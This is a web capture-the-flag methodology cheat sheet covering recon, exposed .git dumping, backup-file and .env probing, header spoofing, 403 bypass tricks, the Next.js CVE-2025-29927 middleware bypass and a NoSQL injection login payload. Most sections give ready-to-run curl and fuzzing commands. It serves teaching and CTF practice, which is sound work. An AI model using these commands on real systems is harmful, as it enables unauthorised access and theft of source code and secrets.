---
title: Web CTF methodology and recon
category: web
tags: [web, recon, methodology, robots.txt, sitemap, .git, git-dumper, backup files, source maps, view-source, headers, curl, burp, devtools, nextjs, middleware, hidden paths, comments, cookies, localStorage]
sources: [https://github.com/zernanvash/cheatsheet, https://github.com/arthaud/git-dumper, https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/index.html, https://github.com/swisskyrepo/PayloadsAllTheThings, https://zhero-web-sec.github.io/research-and-things/nextjs-and-the-corrupt-middleware, https://github.com/internetwache/GitTools]
---
# Web CTF methodology and recon

## First 5 minutes: passive look at the challenge
**When you see:** A URL and maybe a source zip / Dockerfile. Any web challenge at all.
**Try:** Read the challenge text for hints (names like "robots", "cookie monster", "inspector", "git good", "template", "pickle", "jwt" leak the bug class). If source is given, grep it before touching the site (see "Source-given challenges"). Otherwise view-source, open DevTools (Network, Application/Storage, Sources), and request the page with curl to see raw headers.
```bash
curl -sik http://target/                     # headers + body, ignore TLS
curl -sI http://target/                      # headers only (Server, X-Powered-By, Set-Cookie)
curl -s http://target/ | grep -iE "<!--|flag|todo|admin|api|\.js|key|secret"
# Check every linked JS/CSS file, not just the HTML
curl -s http://target/ | grep -oE '(src|href)="[^"]+"' | sort -u
```
**Pitfalls:** Flags are frequently split in pieces across HTML comment, CSS comment, JS file and robots.txt (classic picoCTF "Insp3ct0r"/"Scavenger Hunt" pattern). Minified JS needs prettifying (DevTools `{}` button) before reading.
**Sources:** https://github.com/zernanvash/cheatsheet (guides/picoCTF Web and REV Patterns.md), https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/index.html

## Well-known files: robots.txt, sitemap, security.txt, .well-known
**When you see:** Nothing obvious on the page; challenge mentions "robots", "crawlers", "Google", "hidden".
**Try:** Request standard metadata files; they often list disallowed paths with the flag or admin page.
```bash
for p in robots.txt sitemap.xml .well-known/security.txt security.txt humans.txt crossdomain.xml \
         .htaccess .DS_Store server-status phpinfo.php info.php .env config.php.bak index.php~ \
         package.json composer.json Dockerfile docker-compose.yml swagger.json openapi.json api/docs graphql; do
  printf "%-30s %s\n" "$p" "$(curl -sk -o /dev/null -w '%{http_code} %{size_download}' http://target/$p)"; done
```
**Pitfalls:** A 200 with the same size as the homepage is usually an SPA catch-all route, not a real file. Compare sizes. `.DS_Store` can be parsed with `python3 -m ds_store` / `ds_store_exp` to list hidden filenames.
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/index.html

## Exposed .git directory (git-dumper)
**When you see:** `/.git/HEAD` returns `ref: refs/heads/main`; `/.git/config` downloads; 403 on `/.git/` but 200 on `/.git/HEAD`.
**Try:** Dump the repo, then read history: deleted files, old commits with secrets, stashes, other branches.
```bash
pipx install git-dumper   # or: pip install --user git-dumper
git-dumper http://target/.git/ ./dump
cd dump && git log --all --oneline --stat
git show <commit>                     # look for removed flag/secret
git log -p --all | grep -iE "flag|secret|key|passw"
git stash list; git branch -a; git reflog
# Alternative toolkit: GitTools (gitdumper.sh + extractor.sh) for broken repos
./gitdumper.sh http://target/.git/ out && ./extractor.sh out extracted
```
**Pitfalls:** Directory listing is often disabled; git-dumper handles that by walking refs/objects. Packed objects (`.git/objects/pack/*.pack`) need `packed-refs`/`info/packs`. Also try `.svn/` (svn-extractor/`wc.db`), `.hg/`, `.bzr/`. Dump into an isolated folder: the downloaded `.git/config` is attacker-controlled (hooks/fsmonitor), so do not run git commands from a weird config without checking it.
**Sources:** https://github.com/arthaud/git-dumper, https://github.com/internetwache/GitTools

## Backup, swap and editor files
**When you see:** PHP site, "the developer was editing...", known filename like `index.php`, `login.php`, `config.php`.
**Try:** Request backup variants of each known file. Servers return them as plain text so you get the source.
```bash
for f in index.php login.php config.php admin.php; do for s in .bak .old .orig .save .swp .swo ~ .txt .zip .tar.gz .1 .copy _backup; do
  c=$(curl -sk -o /dev/null -w '%{http_code}' "http://target/$f$s"); [ "$c" != 404 ] && echo "$c $f$s"; done; done
# vim swap: .index.php.swp  -> recover with: vim -r .index.php.swp
curl -s http://target/.index.php.swp -o x.swp && strings x.swp
# Whole-site archives
for a in backup.zip site.zip www.zip backup.tar.gz html.zip web.zip src.zip; do curl -sk -o /dev/null -w "%{http_code} $a\n" http://target/$a; done
```
**Pitfalls:** Use ffuf with `-e .bak,.old,.swp,~` instead of hand loops on bigger targets. Editors: vim `.file.swp`, emacs `#file#` and `file~`, gedit `file~`.
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/index.html

## JavaScript source maps and client-side secrets
**When you see:** React/Vue/Angular/Next.js bundle, `//# sourceMappingURL=main.js.map` at the end of a JS file, Webpack in DevTools Sources tree.
**Try:** Download `.map` files and rebuild original sources; grep for API routes, hardcoded keys, hidden admin endpoints, client-side flag checks.
```bash
curl -s http://target/static/js/main.abc123.js | tail -c 300      # look for sourceMappingURL
curl -s http://target/static/js/main.abc123.js.map -o main.map
npx source-map-unpacker main.map out/      # or: pip install sourcemapper / go install github.com/denandz/sourcemapper@latest
sourcemapper -url http://target/static/js/main.abc123.js.map -output out
grep -rniE "api/|flag|secret|token|admin|password" out/
# Next.js: build manifest lists every route, including hidden pages
curl -s http://target/_next/static/<buildId>/_buildManifest.js
```
**Pitfalls:** Client-side "password checks" in JS are a flag giveaway: reverse the comparison instead of brute forcing. WebAssembly checks: download the `.wasm`, use `wasm2wat`/`wasm-decompile` and `strings`.
**Sources:** https://github.com/denandz/sourcemapper, https://github.com/zernanvash/cheatsheet

## Header-gated pages (User-Agent, Referer, X-Forwarded-For, Date, DNT)
**When you see:** "Only accessible from our browser", "Only local users", "Come from the homepage", "Only in 2018", "Only Swedish visitors", "Do not track". 403 that mentions IP or browser.
**Try:** Spoof the request metadata the app checks.
```bash
curl -s http://target/ -A "PicoBrowser" -e "http://target/" \
  -H "X-Forwarded-For: 127.0.0.1" -H "X-Real-IP: 127.0.0.1" -H "X-Client-IP: 127.0.0.1" \
  -H "X-Originating-IP: 127.0.0.1" -H "True-Client-IP: 127.0.0.1" -H "Forwarded: for=127.0.0.1" \
  -H "Date: Mon, 1 Apr 2018 00:00:00 GMT" -H "DNT: 1" -H "Accept-Language: sv-SE"
# Localhost spoof list: 127.0.0.1, localhost, 0.0.0.0, ::1, 127.1, 2130706433
```
**Pitfalls:** Some apps read only the first or last element of `X-Forwarded-For: a, b`. Also try changing the HTTP method (`HEAD`, `OPTIONS`, `PUT`) - picoCTF "GET aHEAD" hid the flag in a HEAD response header.
**Sources:** https://github.com/zernanvash/cheatsheet (tools/Web Attack Alternatives.md)

## 403/401 bypass tricks (path normalization, method, override headers)
**When you see:** `/admin` returns 403 from a reverse proxy (nginx, Apache, HAProxy) but the backend app might not check.
**Try:** Path mangling and override headers that make proxy and backend disagree.
```bash
for p in "/admin" "/admin/" "//admin" "/./admin" "/admin/." "/%2fadmin" "/admin%20" "/admin%09" "/admin..;/" "/ADMIN" "/admin.json" "/admin;" "/admin?" "/admin#" "/%61dmin"; do
  echo "$(curl -sk -o /dev/null -w '%{http_code}' "http://target$p") $p"; done
curl -i -H "X-Original-URL: /admin" http://target/
curl -i -H "X-Rewrite-URL: /admin" http://target/
curl -i -X POST -H "X-HTTP-Method-Override: GET" http://target/admin
```
**Pitfalls:** `..;/` is a Tomcat/Spring path-parameter trick. Flask/Werkzeug normalizes `//`; nginx `location /admin` will not match `/ADMIN` but a case-insensitive backend might. Tools: `byp4xx`, `4-ZERO-3`, nomore403.
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/403-and-401-bypasses.html

## Next.js middleware auth bypass (CVE-2025-29927, x-middleware-subrequest)
**When you see:** Next.js app (`/_next/` paths, `X-Powered-By: Next.js`, `__NEXT_DATA__`), protected route like `/admin` or `/dashboard` that redirects to `/login` via middleware. Hack4Gov 2025 reportedly had a Next.js middleware challenge.
**Try:** Send the internal header so Next.js thinks the request is a middleware subrequest and skips middleware.
```bash
# Next.js 13.2+ / 14 / 15 (recursion depth 5): repeat the middleware name 5 times
curl -i http://target/admin -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware"
curl -i http://target/admin -H "x-middleware-subrequest: src/middleware:src/middleware:src/middleware:src/middleware:src/middleware"
# Older (12.2 - 13.1): plain name
curl -i http://target/admin -H "x-middleware-subrequest: middleware"
curl -i http://target/admin -H "x-middleware-subrequest: src/middleware"
# Next.js 12 pages-style middleware
curl -i http://target/dashboard -H "x-middleware-subrequest: pages/_middleware"
curl -i http://target/dashboard/admin -H "x-middleware-subrequest: pages/dashboard/_middleware"
```
**Pitfalls:** Fixed in 12.3.5, 13.5.9, 14.2.25, 15.2.3. The value must match the middleware file path (with `src/` if the project uses a src dir). Only works if auth lives only in middleware. Check version via `/_next/static/chunks/` content or `next/package.json` in leaked source. Related Next.js bugs: cache poisoning (CVE-2024-46982), SSRF in Server Actions via Host header (CVE-2024-34351), React Server Components RCE ("React2Shell", CVE-2025-55182, late 2025).
**Sources:** https://zhero-web-sec.github.io/research-and-things/nextjs-and-the-corrupt-middleware, https://vercel.com/blog/postmortem-on-next-js-middleware-bypass, https://www.offsec.com/blog/cve-2025-29927

## Content discovery (directories, files, vhosts, parameters)
**When you see:** Small site with no visible links to the target functionality.
**Try:** Fuzz directories with extensions, then vhosts, then parameters. Filter by size/words to remove noise.
```bash
ffuf -u http://target/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.txt,.bak,.html,.js -fc 404 -t 50
ffuf -u http://target/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -recursion -recursion-depth 2 -fs 1234
gobuster dir -u http://target/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak -t 50
feroxbuster -u http://target/ -x php,txt -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt
# vhosts
ffuf -u http://target/ -H "Host: FUZZ.target.ctf" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs <default_size>
# hidden GET/POST params
ffuf -u "http://target/page.php?FUZZ=1" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs <size>
arjun -u http://target/page.php
```
**Pitfalls:** CTF rules sometimes forbid heavy brute forcing; start with `common.txt` and keep threads modest. Check whether the challenge explicitly says "no fuzzing needed". Rate-limited servers produce false negatives (429/503).
**Sources:** https://github.com/ffuf/ffuf, https://github.com/danielmiessler/SecLists

## Cookies, localStorage and client-side trust
**When you see:** Cookies like `admin=0`, `isAdmin=false`, `role=user`, base64 blobs, `user=eyJ...` (base64 JSON), numeric `uid`.
**Try:** Decode, flip, re-encode. Check DevTools > Application for localStorage/sessionStorage values used by JS to decide access.
```bash
echo 'eyJ1c2VyIjoiZ3Vlc3QifQ==' | base64 -d
curl -s http://target/ -b "admin=1; role=admin; isAdmin=true"
# iterate numeric cookies (picoCTF "Cookies" style)
for i in $(seq 0 40); do echo "$i $(curl -s http://target/check -b "name=$i" | grep -o 'picoCTF{[^}]*}')"; done
```
**Pitfalls:** If the cookie has two or three dot-separated base64 parts it is signed (Flask session, JWT, itsdangerous, Express `s:` cookie) - go to jwt-sessions.md. Bit-flipping (CBC) cookies: picoCTF "More Cookies" used a CBC bit flip on an encrypted cookie.
**Sources:** https://github.com/zernanvash/cheatsheet

## Fingerprinting the stack
**When you see:** Unknown backend.
**Try:** Infer language/framework to pick bug classes: PHP -> type juggling, LFI wrappers, unserialize; Flask -> SSTI, session forging, pickle; Express -> prototype pollution, NoSQL; Spring -> SpEL/actuator; Next.js -> middleware bypass.
```bash
whatweb http://target/
curl -sI http://target/ | grep -iE "server|x-powered-by|set-cookie|x-aspnet|via"
# Cookie names: PHPSESSID=PHP, session=eyJ..=Flask, connect.sid=Express, JSESSIONID=Java, laravel_session, ci_session, _rails_session/
curl -s http://target/doesnotexist_12345     # error page style: Werkzeug, Express "Cannot GET", Whitelabel (Spring), nginx/Apache
curl -s http://target/actuator/env          # Spring Boot actuator leaks
```
**Pitfalls:** Werkzeug debug console at `/console` gives RCE if not PIN-protected; the PIN can be computed from leaked machine-id + MAC + username + module path (LFI chain).
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/werkzeug.html

## Source-given challenges: grep for sinks first
**When you see:** Downloadable source (zip, Dockerfile, app.py, index.js, *.php).
**Try:** Find where the flag lives (env var, file path, DB row, admin bot cookie) and work backwards from sinks. Build the Docker locally to iterate fast.
```bash
grep -rnE "flag|FLAG" .                                  # where is it?
# Python
grep -rnE "render_template_string|eval\(|exec\(|pickle\.loads|yaml\.load|os\.system|subprocess|open\(|send_file|secret_key" .
# Node
grep -rnE "eval\(|Function\(|child_process|exec\(|merge|extend|__proto__|\.render\(|innerHTML|bot|puppeteer|\$where|find\(" .
# PHP
grep -rnE "include|require|eval|system|exec|passthru|shell_exec|unserialize|extract\(|==|strcmp|md5\(|file_get_contents|preg_replace" .
docker compose up --build    # local copy, add prints/debug
```
**Pitfalls:** Check Dockerfile for flag location/filename randomization (`mv flag.txt /flag-$(random).txt` means you need RCE or directory listing, not just file read). Check dependency versions in package.json/requirements.txt for known CVEs.
**Sources:** https://github.com/zernanvash/cheatsheet (blueprints/Web Exploit Blueprint.md)

## Proxy everything through Burp / Caido
**When you see:** Multi-step forms, JS-built requests, hidden fields, client-side validation.
**Try:** Intercept, remove client-side restrictions, replay in Repeater, change methods, content types (form <-> JSON <-> XML), and parameter types (string -> array/object).
```bash
# Send curl through Burp
curl -x http://127.0.0.1:8080 -k http://target/
# Content-type switch tests
curl -s http://target/login -H "Content-Type: application/json" -d '{"username":"admin","password":{"$ne":null}}'
curl -s http://target/login -d 'username=admin&password[]=x'           # PHP array -> type confusion
```
**Pitfalls:** Burp Community Intruder is throttled: use ffuf or a Python script for brute force. Remember `-k` for self-signed TLS.
**Sources:** https://portswigger.net/burp/documentation
